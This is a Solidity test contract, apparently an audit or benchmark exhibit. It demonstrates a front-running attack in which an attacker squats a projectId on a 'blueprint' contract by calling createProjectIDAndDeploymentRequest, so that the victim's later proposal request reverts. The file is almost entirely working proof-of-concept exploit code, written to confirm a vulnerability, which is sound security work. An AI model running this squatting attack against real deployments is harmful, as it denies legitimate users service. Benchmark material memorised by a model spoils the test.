// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));

        // probe before: victim's legitimate proposal request on a fresh projectId succeeds
        bytes memory dataA = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidA, "proposal", "https://app.crestal.network"
        );
        vm.prank(victim);
        bool okBefore = _probe("proposalRequest", address(blueprint), dataA);
        assertTrue(okBefore, "legit proposal request failed before attack");

        // attack: attacker squats pidB with a deployment request, skipping the proposal stage
        vm.prank(attacker);
        (bool okAttack, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pidB, "proposal", "https://app.crestal.network"
            )
        );
        assertTrue(okAttack, "attacker deployment request rejected");

        // probe after: victim's fresh proposal request on pidB now reverts (projectId already exists)
        bytes memory dataB = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidB, "proposal", "https://app.crestal.network"
        );
        vm.prank(victim);
        bool okAfter = _probe("proposalRequest", address(blueprint), dataB);
        assertFalse(okAfter, "victim proposal request still succeeded after attacker squat");
    }
}
